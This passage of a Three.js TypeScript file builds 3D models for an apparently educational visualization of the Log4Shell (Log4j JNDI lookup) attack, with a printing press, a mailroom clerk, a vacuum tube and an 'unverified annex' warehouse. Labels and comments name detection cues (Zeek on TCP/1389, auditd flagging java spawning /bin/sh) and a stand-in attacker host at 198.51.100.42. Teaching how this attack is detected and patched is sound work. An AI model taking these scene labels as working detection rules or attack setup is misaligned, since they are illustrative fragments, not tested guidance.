  for (let i = 0; i < toothCount; i++) {
    const a = (i / toothCount) * Math.PI * 2;
    const tooth = new THREE.Mesh(
      new THREE.BoxGeometry(0.11, 0.15, 0.14),
      mat
    );
    tooth.position.set(
      Math.cos(a) * (radius + 0.06),
      Math.sin(a) * (radius + 0.06),
      0
    );
    tooth.rotation.z = a;
    gear.add(tooth);
  }
  return gear;
}

export function buildCopperPrintingPress(
  palette: MailroomPbrPalette,
  opts: { includeLiteralShield?: boolean } = {}
): CopperPressAssembly {
  const { includeLiteralShield = true } = opts;
  const group = new THREE.Group();

  // Heavy Cast-Iron Machine Bed grounded at y = 0
  const baseBed = new THREE.Mesh(
    new THREE.BoxGeometry(2.75, 0.56, 1.85),
    palette.castIronMat
  );
  baseBed.position.y = 0.28;
  baseBed.castShadow = true;
  baseBed.receiveShadow = true;
  group.add(baseBed);

  // Brass leveling feet
  for (const [fx, fz] of [
    [-1.22, -0.78],
    [1.22, -0.78],
    [-1.22, 0.78],
    [1.22, 0.78],
  ]) {
    const foot = new THREE.Mesh(
      new THREE.CylinderGeometry(0.12, 0.16, 0.12, 10),
      palette.brushedBrassMat
    );
    foot.position.set(fx, 0.06, fz);
    group.add(foot);
  }

  // Left & Right Riveted Copper Press Columns framing the exposed Gear Chamber!
  for (const cx of [-1.14, 1.14]) {
    const col = new THREE.Mesh(
      new THREE.BoxGeometry(0.38, 1.95, 1.62),
      palette.copperPressMat
    );
    col.position.set(cx, 1.52, 0);
    col.castShadow = true;
    col.receiveShadow = true;
    group.add(col);
  }

  // Back Copper Bulkhead Plate + Top Arch Crown
  const backPlate = new THREE.Mesh(
    new THREE.BoxGeometry(2.65, 1.95, 0.24),
    palette.copperPressMat
  );
  backPlate.position.set(0, 1.52, -0.68);
  backPlate.castShadow = true;
  group.add(backPlate);

  const crown = new THREE.Mesh(
    new THREE.BoxGeometry(2.78, 0.34, 1.72),
    palette.copperPressMat
  );
  crown.position.set(0, 2.6, 0);
  crown.castShadow = true;
  group.add(crown);

  // Pneumatic Dispatch Manifold Dome atop the press (connects to overhead vacuum tube!)
  const manifold = new THREE.Mesh(
    new THREE.CylinderGeometry(0.42, 0.54, 0.52, 16),
    palette.brushedBrassMat
  );
  manifold.position.set(0.45, 2.98, 0);
  manifold.castShadow = true;
  group.add(manifold);

  // Brass Pressure Dial Gauge on left front column
  const dialFrame = new THREE.Mesh(
    new THREE.CylinderGeometry(0.24, 0.24, 0.1, 16),
    palette.brushedBrassMat
  );
  dialFrame.rotation.x = Math.PI / 2;
  dialFrame.position.set(-1.14, 1.92, 0.84);
  group.add(dialFrame);
  const dialFace = new THREE.Mesh(
    new THREE.CylinderGeometry(0.2, 0.2, 0.11, 16),
    palette.parchmentMat
  );
  dialFace.rotation.x = Math.PI / 2;
  dialFace.position.set(-1.14, 1.92, 0.85);
  group.add(dialFace);
  const pressureNeedle = new THREE.Mesh(
    new THREE.BoxGeometry(0.03, 0.17, 0.03),
    palette.crimsonAlertMat
  );
  pressureNeedle.position.set(-1.14, 1.96, 0.92);
  group.add(pressureNeedle);

  // Twin Rotating Rubber Printing Rollers + Continuous Printed Paper Ledger Scroll!
  const inkRollers: THREE.Mesh[] = [];
  for (const ry of [0.88, 1.24]) {
    const roller = new THREE.Mesh(
      new THREE.CylinderGeometry(0.14, 0.14, 1.88, 14),
      palette.castIronMat
    );
    roller.rotation.z = Math.PI / 2;
    roller.position.set(0, ry, 0.22);
    group.add(roller);
    inkRollers.push(roller);
  }

  const paperSheet = new THREE.Mesh(
    new THREE.BoxGeometry(1.75, 0.025, 0.95),
    new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: palette.ledgerPaperTexture,
      roughness: 0.78,
    })
  );
  paperSheet.position.set(0, 0.88, 0.88);
  paperSheet.rotation.x = 0.24;
  group.add(paperSheet);

  // 3 Interlocking Toothed Brass Lookup Gears (`MessagePatternConverter` -> `JndiLookup`)
  const gears: THREE.Group[] = [];
  const gearSpecs: [number, number, number, number][] = [
    [-0.5, 1.82, 0.34, 10],
    [0.06, 1.96, 0.28, 8],
    [0.54, 1.78, 0.32, 10],
  ];
  for (const [gx, gy, gr, teeth] of gearSpecs) {
    const g = buildToothedGear(
      gr,
      teeth,
      palette.brushedBrassMat,
      palette.crimsonAlertMat
    );
    g.position.set(gx, gy, 0.14);
    group.add(g);
    gears.push(g);
  }

  // Hinged Brass-Framed Cutaway Glass Inspection Hatch covering the front gear chamber
  const cutawayHood = new THREE.Group();
  cutawayHood.position.set(0, 2.44, 0.82);

  const glassPane = new THREE.Mesh(
    new THREE.BoxGeometry(1.94, 1.76, 0.06),
    palette.cutawayGlassMat
  );
  glassPane.position.set(0, -0.9, 0);
  cutawayHood.add(glassPane);

  for (const [bx, by, bw, bh] of [
    [0, -0.02, 2.02, 0.09],
    [0, -1.78, 2.02, 0.09],
    [-0.98, -0.9, 0.09, 1.82],
    [0.98, -0.9, 0.09, 1.82],
  ] as [number, number, number, number][]) {
    const frameBar = new THREE.Mesh(
      new THREE.BoxGeometry(bw, bh, 0.1),
      palette.brushedBrassMat
    );
    frameBar.position.set(bx, by, 0);
    cutawayHood.add(frameBar);
  }
  group.add(cutawayHood);

  // Bolt-On Glowing Emerald Literal-Ink Shield Plate (Log4j 2.17.1+ Patched State!)
  const literalShield = new THREE.Group();
  literalShield.position.set(0, 1.56, 0.94);
  literalShield.visible = false;
  if (includeLiteralShield) {
    const shieldBody = new THREE.Mesh(
      new THREE.BoxGeometry(2.12, 1.05, 0.12),
      new THREE.MeshStandardMaterial({
        color: 0xffffff,
        map: palette.literalShieldTexture,
        emissive: 0x059669,
        emissiveIntensity: 0.35,
        roughness: 0.32,
        metalness: 0.38,
      })
    );
    literalShield.add(shieldBody);
    const shieldRim = new THREE.Mesh(
      new THREE.BoxGeometry(2.22, 1.15, 0.08),
      palette.emeraldAirlockMat
    );
    shieldRim.position.z = -0.03;
    literalShield.add(shieldRim);
  }
  group.add(literalShield);

  return {
    group,
    cutawayHood,
    gears,
    inkRollers,
    literalShield,
    pressureNeedle,
  };
}

// ---------------------------------------------------------------------------
// 5. Articulated Mailroom Clerk Hoisting a Heavy Steel Workshop Wrench (auditd)
// ---------------------------------------------------------------------------

export interface MailroomClerkAssembly {
  group: THREE.Group;
  wrenchArm: THREE.Group;
  head: THREE.Group;
}

export function buildMailroomClerkWithWrench(
  palette: MailroomPbrPalette
): MailroomClerkAssembly {
  const group = new THREE.Group();

  // Boots & Legs
  for (const lx of [-0.14, 0.14]) {
    const leg = new THREE.Mesh(
      new THREE.CylinderGeometry(0.085, 0.09, 0.72, 10),
      palette.castIronMat
    );
    leg.position.set(lx, 0.36, 0);
    leg.castShadow = true;
    group.add(leg);
  }

  // Torso in blue mailroom apron over crisp white shirt
  const torso = new THREE.Mesh(
    new THREE.CylinderGeometry(0.24, 0.28, 0.78, 12),
    palette.clerkShirtMat
  );
  torso.position.y = 1.08;
  torso.castShadow = true;
  group.add(torso);

  const apron = new THREE.Mesh(
    new THREE.BoxGeometry(0.42, 0.76, 0.16),
    palette.clerkApronMat
  );
  apron.position.set(0, 0.96, 0.17);
  group.add(apron);

  // Brass Staff Name Badge
  const badge = new THREE.Mesh(
    new THREE.BoxGeometry(0.14, 0.08, 0.03),
    palette.brushedBrassMat
  );
  badge.position.set(-0.1, 1.24, 0.26);
  group.add(badge);

  // Head + Mailroom Visor Cap
  const head = new THREE.Group();
  head.position.set(0, 1.66, 0.02);
  const skull = new THREE.Mesh(
    new THREE.SphereGeometry(0.19, 14, 12),
    palette.clerkSkinMat
  );
  skull.castShadow = true;
  head.add(skull);
  const cap = new THREE.Mesh(
    new THREE.CylinderGeometry(0.2, 0.18, 0.11, 12),
    palette.clerkApronMat
  );
  cap.position.y = 0.13;
  head.add(cap);
  const brim = new THREE.Mesh(
    new THREE.BoxGeometry(0.24, 0.03, 0.15),
    palette.castIronMat
  );
  brim.position.set(0, 0.09, 0.17);
  head.add(brim);
  group.add(head);

  // Left resting arm
  const leftArm = new THREE.Mesh(
    new THREE.CapsuleGeometry(0.075, 0.42, 6, 8),
    palette.clerkShirtMat
  );
  leftArm.position.set(-0.32, 1.1, 0.06);
  leftArm.rotation.z = 0.18;
  group.add(leftArm);

  // Right articulated arm gripping an unmistakable Oversized Workshop Pipe Wrench!
  const wrenchArm = new THREE.Group();
  wrenchArm.position.set(0.32, 1.34, 0.04);
  const rightSleeve = new THREE.Mesh(
    new THREE.CapsuleGeometry(0.075, 0.42, 6, 8),
    palette.clerkShirtMat
  );
  rightSleeve.position.set(0.04, -0.18, 0.14);
  rightSleeve.rotation.x = -0.45;
  wrenchArm.add(rightSleeve);

  const hand = new THREE.Mesh(
    new THREE.SphereGeometry(0.07, 8, 8),
    palette.clerkSkinMat
  );
  hand.position.set(0.04, -0.34, 0.3);
  wrenchArm.add(hand);

  // Heavy Red-Handled Steel Workshop Wrench (signals java -> /bin/sh execve anomaly!)
  const wrenchHandle = new THREE.Mesh(
    new THREE.BoxGeometry(0.08, 0.72, 0.05),
    palette.crimsonAlertMat
  );
  wrenchHandle.position.set(0.04, -0.1, 0.34);
  wrenchHandle.rotation.x = 0.35;
  wrenchArm.add(wrenchHandle);

  const wrenchJaw = new THREE.Mesh(
    new THREE.BoxGeometry(0.22, 0.18, 0.08),
    palette.steelFrameMat
  );
  wrenchJaw.position.set(0.08, 0.24, 0.46);
  wrenchArm.add(wrenchJaw);

  group.add(wrenchArm);
  return { group, wrenchArm, head };
}

// ---------------------------------------------------------------------------
// 6. Overhead Street Glass Vacuum Tube, Zeek Sensor & Emerald Airlock Valve
// ---------------------------------------------------------------------------

export interface StreetVacuumTubeAssembly {
  group: THREE.Group;
  canister: THREE.Group;
  zeekSensorRing: THREE.Mesh;
  airlockGate: THREE.Group;
  airlockX: number;
  startX: number;
  endX: number;
}

export function buildStreetVacuumTubeWithAirlock(
  palette: MailroomPbrPalette,
  startX: number,
  endX: number,
  y = 3.05,
  z = 0.2
): StreetVacuumTubeAssembly {
  const group = new THREE.Group();
  const length = Math.max(2.0, endX - startX);
  const midX = (startX + endX) * 0.5;
  const airlockX = startX + length * 0.44;

  // Transparent Pneumatic Glass Tube
  const tube = new THREE.Mesh(
    new THREE.CylinderGeometry(0.32, 0.32, length, 20, 1, true),
    palette.pneumaticGlassMat
  );
  tube.rotation.z = Math.PI / 2;
  tube.position.set(midX, y, z);
  group.add(tube);

  // Brass Support Flange Collars along the tube
  for (let i = 0; i <= 4; i++) {
    const cx = startX + (i / 4) * length;
    const collar = new THREE.Mesh(
      new THREE.TorusGeometry(0.34, 0.04, 8, 20),
      palette.brushedBrassMat
    );
    collar.rotation.y = Math.PI / 2;
    collar.position.set(cx, y, z);
    group.add(collar);
  }

  // Glowing Crimson Brass-Capped Pneumatic Dispatch Canister inside the tube!
  const canister = new THREE.Group();
  canister.position.set(startX + 0.35, y, z);
  const canBody = new THREE.Mesh(
    new THREE.CylinderGeometry(0.2, 0.2, 0.68, 14),
    palette.crimsonAlertMat
  );
  canBody.rotation.z = Math.PI / 2;
  canister.add(canBody);
  for (const cx of [-0.34, 0.34]) {
    const cap = new THREE.Mesh(
      new THREE.CylinderGeometry(0.22, 0.22, 0.1, 14),
      palette.brushedBrassMat
    );
    cap.rotation.z = Math.PI / 2;
    cap.position.x = cx;
    canister.add(cap);
  }
  group.add(canister);

  // Rotating Sky-Blue Zeek Radar Sensor Ring mounted on the tube (`Zeek TCP/1389`)
  const zeekSensorRing = new THREE.Mesh(
    new THREE.TorusGeometry(0.46, 0.055, 10, 24),
    palette.skyCameraMat.clone()
  );
  zeekSensorRing.rotation.y = Math.PI / 2;
  zeekSensorRing.position.set(startX + length * 0.68, y, z);
  group.add(zeekSensorRing);

  // Twin-Column Hydraulic Emerald Airlock Valve Housing straddling the tube!
  for (const vz of [-0.55, 0.55]) {
    const col = new THREE.Mesh(
      new THREE.BoxGeometry(0.24, 1.9, 0.18),
      palette.castIronMat
    );
    col.position.set(airlockX, y + 0.3, z + vz);
    group.add(col);
  }
  const valveHeader = new THREE.Mesh(
    new THREE.BoxGeometry(0.42, 0.26, 1.32),
    palette.steelFrameMat
  );
  valveHeader.position.set(airlockX, y + 1.24, z);
  group.add(valveHeader);

  // Dropping Solid Emerald Airlock Bulkhead Gate (slams straight across the tube!)
  const airlockGate = new THREE.Group();
  airlockGate.position.set(airlockX, y + 0.92, z);
  const gateSlab = new THREE.Mesh(
    new THREE.BoxGeometry(0.22, 0.96, 1.04),
    palette.emeraldAirlockMat
  );
  airlockGate.add(gateSlab);
  const gateStripe = new THREE.Mesh(
    new THREE.BoxGeometry(0.25, 0.14, 1.06),
    palette.brushedBrassMat
  );
  gateStripe.position.y = -0.34;
  airlockGate.add(gateStripe);
  group.add(airlockGate);

  return {
    group,
    canister,
    zeekSensorRing,
    airlockGate,
    airlockX,
    startX,
    endX,
  };
}

// ---------------------------------------------------------------------------
// 7. Unverified Street Annex Warehouse & Revolving Workshop Siren Beacon
// ---------------------------------------------------------------------------

export interface AnnexWarehouseAssembly {
  group: THREE.Group;
  sirenLamp: THREE.Mesh;
  sirenSpinRig: THREE.Group;
  antennaDish: THREE.Group;
}

export function buildAnnexWarehouseKiosk(
  palette: MailroomPbrPalette,
  trackTextures: THREE.Texture[]
): AnnexWarehouseAssembly {
  const group = new THREE.Group();

  // Dark Brick Unverified Annex Warehouse Body grounded at y = 0
  const body = new THREE.Mesh(
    new THREE.BoxGeometry(2.35, 3.25, 2.2),
    palette.annexBrickMat
  );
  body.position.y = 1.62;
  body.castShadow = true;
  body.receiveShadow = true;
  group.add(body);

  // Corrugated steel pitched roof
  const roof = new THREE.Mesh(
    new THREE.ConeGeometry(1.85, 0.78, 4),
    palette.castIronMat
  );
  roof.rotation.y = Math.PI / 4;
  roof.position.y = 3.62;
  roof.castShadow = true;
  group.add(roof);

  // Barred steel loading-bay roller shutter on front face
  const shutter = new THREE.Mesh(
    new THREE.BoxGeometry(1.38, 1.52, 0.1),
    palette.steelFrameMat
  );
  shutter.position.set(0, 0.84, 1.11);
  group.add(shutter);

  // Brass Warning Signboard: ANNEX WAREHOUSE · TCP/1389
  const signTex = createMailroomPlaqueTexture(
    'UNVERIFIED ANNEX',
    '198.51.100.42 · TCP/1389',
    '#F43F5E',
    trackTextures
  );
  const sign = new THREE.Mesh(
    new THREE.BoxGeometry(1.96, 0.56, 0.08),
    new THREE.MeshStandardMaterial({
      color: 0xffffff,
      map: signTex,
      roughness: 0.38,
      metalness: 0.32,
    })
  );
  sign.position.set(0, 2.38, 1.14);
  group.add(sign);

  // Rooftop External Directory Receiver Dish
  const antennaDish = new THREE.Group();
  antennaDish.position.set(-0.68, 3.85, 0.2);
  const mast = new THREE.Mesh(
    new THREE.CylinderGeometry(0.04, 0.05, 0.58, 8),
    palette.steelFrameMat
  );
  mast.position.y = 0.28;
  antennaDish.add(mast);
  const dish = new THREE.Mesh(
    new THREE.SphereGeometry(0.32, 12, 8, 0, Math.PI * 2, 0, Math.PI * 0.45),
    palette.steelFrameMat
  );
  dish.rotation.z = Math.PI * 0.65;
  dish.position.set(-0.08, 0.62, 0);
  antennaDish.add(dish);
  group.add(antennaDish);

  // Revolving Facility Siren Lamp atop roof mast (`auditd java -> sh`)
  const sirenMast = new THREE.Mesh(
    new THREE.CylinderGeometry(0.06, 0.08, 0.42, 8),
    palette.castIronMat
  );
  sirenMast.position.y = 4.18;
  group.add(sirenMast);

  const sirenLamp = new THREE.Mesh(
    new THREE.SphereGeometry(0.28, 16, 14),
    palette.skyCameraMat.clone()
  );
  sirenLamp.position.y = 4.52;
  group.add(sirenLamp);

  const sirenSpinRig = new THREE.Group();
  sirenSpinRig.position.y = 4.52;
  const coneMat = new THREE.MeshBasicMaterial({
    color: 0xf43f5e,
    transparent: true,
    opacity: 0.26,
    depthWrite: false,
    side: THREE.DoubleSide,
  });
  const cone = new THREE.Mesh(
    new THREE.ConeGeometry(0.85, 3.4, 16, 1, true),
    coneMat
  );
  cone.rotation.z = Math.PI / 2;
  cone.position.x = -1.8;
  sirenSpinRig.add(cone);
  sirenSpinRig.visible = false;
  group.add(sirenSpinRig);

  return { group, sirenLamp, sirenSpinRig, antennaDish };
}

// ---------------------------------------------------------------------------
// Deterministic Cleanup Utility
// ---------------------------------------------------------------------------

export function disposeStepScene(
  root: THREE.Group,
  textures: THREE.Texture[]
): void {
  root.traverse((obj) => {
    const mesh = obj as THREE.Mesh;
    if (mesh.geometry) mesh.geometry.dispose();
    if (mesh.material) {
      if (Array.isArray(mesh.material)) {
        for (const m of mesh.material) m.dispose();
      } else {
        mesh.material.dispose();
      }
    }
  });
  for (const tex of textures) tex.dispose();
}
